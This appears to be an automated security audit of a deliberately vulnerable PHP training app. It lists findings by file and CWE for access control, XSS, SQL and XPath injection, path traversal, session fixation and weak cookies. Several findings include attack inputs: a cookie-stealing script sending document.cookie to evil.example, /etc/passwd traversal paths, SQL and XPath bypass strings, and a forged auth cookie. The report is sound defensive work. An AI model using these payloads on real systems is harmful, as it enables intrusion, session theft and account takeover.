
## challenges/single/AccessControlMatrix/index.php



### HIGH Broken access control due to excessive role permissions
- **File**: `challenges/single/AccessControlMatrix/index.php:139`
- **CWE**: CWE-285
- **Evidence**:
```
          \jf::$RBAC->Permissions->Assign($roleId2, $permId5);
```
- **Explanation**: `$roleId2` is the low-privileged `user` role and `$permId5` is the `account_manager` permission. Assigning this permission to the user role allows an authenticated user who should not have account-manager access to request `resource=account_manager` and have `\jf::Check()` return access granted. This is an authorization bypass / excessive privilege flaw that can expose or allow manipulation of restricted account-management functionality.

### MEDIUM Reflected cross-site scripting
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
              $string = "<h4>User $_POST[user] [".
                  $userRoleTitle."] requested Resource $resource : ";
  
              if (\jf::Check($resource, $userId)) {
  
                  $string .= "<span class='text-success'>Access Granted</span></h4>";
                  if ($resource == "account_manager" && $userId != ($this->getUserId("Mark"))) {
                      $this->setCompleted(true);
                  }
  
              } else {
                  $string .= "<span class='text-danger'>Access Denied</span></h4>";
              }
  
              $this->htmlContent .= $string;
```
- **Explanation**: The code inserts untrusted `$_POST['user']` and `$_POST['resource']` directly into HTML without encoding. An attacker can send a crafted POST request containing `<script>` or event-handler payloads in `user` or `resource`. When the response is rendered, the injected JavaScript executes in the victim's browser, enabling session theft, defacement, or other malicious actions.

## challenges/single/BusinessLayerAccessControl/index.php



### [CRITICAL] Missing server-side authorization for user deletion
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-285
- **Evidence**:
```
              } elseif ($_POST['action'] == "Delete") {
                  $loggedUser = $this->getSessionData(self::SESSION_NAME);
  
                  if ($_POST['user'] == $loggedUser) {
                      //User trying to delete himself. Error!!
                      $this->addErrorMessage("Cannot delete itself");
                  } else {
  
                      $loggedInUserRole = $this->getRole($loggedUser);
                      if ($loggedInUserRole == "employee") {
                          $this->setCompleted(true);
                      }
  
                      $this->deleteUser($_POST['user']);
                  }
```
- **Explanation**: The delete capability is only hidden in the UI for non-admins. The server does not check that the current session user has the admin role before calling `deleteUser($_POST['user'])`. A low-privilege authenticated user can submit `action=Delete` with any victim `user` id and delete that user. Because the action branch also does not verify that a session exists, a direct request without the lesson session can reach the same code path, making the flaw more severe. Impact: arbitrary account deletion, data loss, and denial of service.

### [HIGH] Insecure direct object reference exposes arbitrary user details
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87`
- **CWE**: CWE-639
- **Evidence**:
```
              } elseif ($_POST['action'] == "View") {
                  $this->showScreen3();
                  return true;
```
- **Explanation**: `showScreen3()` retrieves the user specified by `$_POST['user']` and renders sensitive fields such as `salary`, `cc_no`, and `cc_limit` without any ownership or role check. Any logged-in user (or an unauthenticated request if the endpoint is reachable) can enumerate user ids and view other users' PII and financial data. Impact: disclosure of credit card numbers and personal information.

### [MEDIUM] Plaintext password storage
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```
          $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
- **Explanation**: Passwords are stored in cleartext and validated by direct database comparison; `reset()` also inserts known plaintext credentials such as `larry` and `john`. If the database, backup, or source code is exposed, all user credentials are disclosed, enabling account takeover and lateral movement.

## challenges/single/FailOpenAuthentication/index.php



### [HIGH] Fail-open authentication bypass due to exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:76`
- **CWE**: CWE-754
- **Evidence**:
```
            $this->saveSessionData(self::SESSION_NAME, $_POST['username']);
            
            try {
                if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                    // Login successful using valid credentials
                    // Do nothing
                } else {
                    // Login not successful. Delete the session, show the message
                    $this->deleteSessionData(self::SESSION_NAME);
                    $this->addErrorMessage("Invalid username or password");
                }
            } catch (\Exception $e) {
                // Because of the exception session
                // is not deleted and Login in successful
                $this->setCompleted(true);
            }
```
- **Explanation**: The session is populated with the submitted username before credential validation. If any exception occurs inside the `try` block, the failure path that deletes the session is skipped, leaving the attacker-controlled session value in place. The subsequent `getSessionData()` check then treats the request as authenticated, allowing an attacker who can force an error during authentication to bypass login.

### [MEDIUM] Hardcoded credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: The application uses fixed, weak credentials embedded in source code. Anyone who can read the source, obtain the repository, or discover the default values can authenticate to the application without legitimate credential management or rotation.

## challenges/single/ForcedBrowsing/index.php



### [MEDIUM] Forced browsing / broken access control to configuration page
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-284
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The configuration page is reached solely by a user-supplied `__r` value ending in `/conf`. No authentication or authorization check is performed, so an attacker can discover or guess the URL and access the configuration functionality (shown as allowing admin password reset) without valid access rights. This is a concrete forced browsing / improper access control weakness.

## challenges/single/ForgotPassword/index.php



### HIGH Hardcoded credentials
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```
      const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The administrator password is embedded directly in source code. Anyone who can read the repository, source files, backups, or deployed application files can obtain this credential and authenticate as admin. Secrets should be stored in a secure vault, environment store, or database with appropriate protection, and should be rotated if exposed.

### HIGH Insecure password reset mechanism
- **File**: `challenges/single/ForgotPassword/index.php:73`
- **CWE**: CWE-640
- **Evidence**:
```
              if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
                  // If the submission is correct
                  $this->setCompleted(true);
  
                  //Remove the form
                  $this->htmlContent = substr($this->htmlContent, 0, strpos($this->htmlContent, "<!--BeginForm-->"));
  
                  //Show the password
                  $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
                  $this->htmlContent .= $message;
```
- **Explanation**: The endpoint discloses the plaintext password to anyone who supplies the username and favorite color. There is no authentication, one-time reset token, rate limiting, or lockout, so an attacker can brute-force or enumerate the small set of possible colors and obtain the admin password. This enables account takeover. A secure password recovery flow should issue a single-use token and force a password change rather than reveal the existing password.

## challenges/single/HTTPOnly/index.php



### MEDIUM Sensitive cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `unique2u` cookie is created with the `HttpOnly` flag explicitly disabled and without the `Secure` flag. If the application has any XSS or another mechanism that allows JavaScript execution in the same origin, an attacker can read `document.cookie`, exfiltrate the cookie, and use it to hijack the associated session or impersonate the user. Because `Secure` is not set, the cookie can also be transmitted over unencrypted HTTP connections, exposing it to network interception.

## challenges/single/HiddenFields/index.php



### [MEDIUM] Parameter tampering of client-side hidden fields
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-472
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The server trusts the client-supplied `price` and `quantity` values from the hidden form fields and uses them to calculate the displayed charge and determine lesson completion. An attacker can intercept the POST request and modify the hidden `price` field, for example setting it to `0`, `1`, or a negative value, to satisfy the completion condition or manipulate the reported amount. In a real transactional application, the same pattern would allow purchase at an attacker-controlled price.

## challenges/single/LogSpoofing/index.php



### HIGH Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is decoded and appended directly to HTML without context-aware output encoding. An attacker can submit a username containing a script payload such as `<script>alert(document.cookie)</script>` or an event-handler payload such as `<img src=x onerror=alert(1)>`. The payload is reflected in the response and executed in the victim’s browser, enabling session hijacking, defacement, or malicious actions under the victim’s identity. The value should be encoded before insertion into HTML, for example with `htmlspecialchars($userName, ENT_QUOTES, 'UTF-8')`.

## challenges/single/NumericSQLInjection/index.php



### CRITICAL SQL injection in weather station query
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `station` POST parameter is passed to `getWeatherInfo()` without sanitization or parameterization and concatenated directly into the SQL statement. An attacker can submit `station=101 OR 1=1` to retrieve all rows, or use boolean-based, UNION-based, or stacked-query payloads to read or modify data in the database. This can expose sensitive tables and compromise application data integrity.

### MEDIUM Reflected cross-site scripting via station parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:88`
- **CWE**: CWE-79
- **Evidence**:
```
            $this->htmlContent .= "<div class='alert alert-warning'>
                  SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `station` POST value is inserted into HTML without output encoding. An attacker can supply a payload such as `station=<img src=x onerror=alert(1)>` or `station=<script>alert(1)</script>`; when a victim submits or is lured to a crafted POST request, the browser executes the script in the application's origin, enabling session hijacking, credential theft, or malicious actions on behalf of the user.

## challenges/single/PathBasedAccessControl/index.php



### HIGH Path traversal allowing arbitrary file read
- **File**: `challenges/single/PathBasedAccessControl/index.php:87`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The `file` POST parameter is concatenated directly to `$allowedDir` without sanitization or validation. An attacker can submit values such as `../../../etc/passwd` or `../../../../etc/shadow` (depending on permissions) to make `$filePath` point outside the intended `files/` directory. `file_exists()` and `file_get_contents()` then disclose arbitrary local files, potentially exposing credentials, configuration, or other sensitive data.

## challenges/single/SessionFixation/index.php



### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: The application contains a fixed username and password in source code. Anyone who can reach the login form can authenticate as Jane without knowing a real secret, leading to unauthorized access to the account or lesson state.

### [MEDIUM] Stored cross-site scripting
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= $emailContent;
```
- **Explanation**: `$emailContent` originates from `$_POST['content']` and is stored in the session without sanitization. When stage 2 is rendered, any HTML or JavaScript submitted by an attacker is executed in the victim's browser if the victim is induced to submit the payload, allowing session cookie theft or other malicious actions.

### [MEDIUM] Session fixation due to missing session ID regeneration after login
- **File**: `challenges/single/SessionFixation/index.php:89`
- **CWE**: CWE-384
- **Evidence**:
```
if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
    // Valid Login
    $this->saveSessionData(self::SESSION_LEVEL, 4);
}
```
- **Explanation**: The code performs a login and changes session state but does not regenerate the PHP session identifier. An attacker who fixes the victim's session ID before authentication can use the same known session ID after the victim logs in, allowing access to the authenticated session and any data stored in it.

## challenges/single/WeakAuthenticationCookie/index.php



### [HIGH] Predictable authentication cookie enables session forgery
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:91`
- **CWE**: CWE-330
- **Evidence**:
```
          if (isset($_COOKIE[self::AUTH_COOKIE])) {

              if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
                  $this->showWelcomeMessage(self::USERNAME1);
              } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
                  $this->showWelcomeMessage(self::USERNAME2);
              } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
                  // If the cookie is correctly guessed
                  $this->showWelcomeMessage(self::USERNAME3);
                  $this->setCompleted(true);
              }
          }
```
- **Explanation**: The `AuthCookie` is not a random, server-issued secret. It is derived from a known username and the hard-coded `SALT` using `encode()`, which only increments each character and reverses the string. An attacker can compute the valid cookie for any of the known users (for example, `AuthCookie=65432fdjmb` for `alice`) and send it to bypass authentication and access the logged-in functionality.

### [MEDIUM] Hard-coded credentials and weak static salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32`
- **CWE**: CWE-798
- **Evidence**:
```
      const USERNAME1 = "webgoat";
      const USERNAME2 = "owasp";
      const USERNAME3 = "alice";
      const SALT = "12345";
```
- **Explanation**: The application stores known usernames and a static weak salt in source code and accepts the username as the password for the first two accounts. Anyone who can read the source, binary, or configuration can authenticate directly or compute the predictable authentication cookie, leading to account takeover/authentication bypass.

### [LOW] Authentication cookie set without HttpOnly/Secure/SameSite protections
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004
- **Evidence**:
```
                  setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: The authentication cookie is created without `HttpOnly`, `Secure`, or `SameSite` attributes. This makes the cookie readable by JavaScript and transmissible over non-HTTPS or cross-site requests, increasing the risk of session hijacking if any XSS or cross-site request flaw exists.

## challenges/single/XPATHInjection/index.php



### HIGH XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-74
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-controlled `username` and `pass` values are interpolated directly into an XPath expression. An attacker can break out of the string literal and inject XPath predicates, for example by supplying `' or '1'='1` in both fields, to bypass the intended `loginID` and `passwd` checks. This can allow authentication bypass and unauthorized disclosure of employee records from the XML data.

## challenges/single/XSS1/index.php



### HIGH Reflected Cross-Site Scripting
- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The `pin` request parameter is copied directly into HTML without output encoding. An attacker can submit a crafted `pin` value containing HTML/JavaScript (for example, a `<script>` tag or event-handler payload), causing the server to reflect executable script in the victim’s browser. This allows session hijacking, credential theft, or other client-side attacks in the context of the application.

## challenges/single/XSS2/index.php



### [HIGH] Stored Cross-Site Scripting in message rendering
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: User-controlled input from `$_POST['message']` is stored without sanitization or output encoding and later rendered directly into HTML. An attacker can submit a payload such as `<script>document.location='https://evil.example/?c='+document.cookie</script>` through the lesson form, causing it to execute in the browser of any user who views the stored message. This enables session hijacking, credential theft, or malicious actions on behalf of the victim.

## challenges/single/XSS3/index.php



### [MEDIUM] Reflected cross-site scripting via unsanitized POST message
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: An attacker can submit a crafted `message` value containing HTML/JavaScript (for example, `<script>...`) through the lesson form. The value is forwarded to `addMessage` without HTML encoding or validation, and the lesson framework renders the message in the response. The injected markup/script executes in the victim's browser, enabling session theft, defacement, or further client-side attacks.
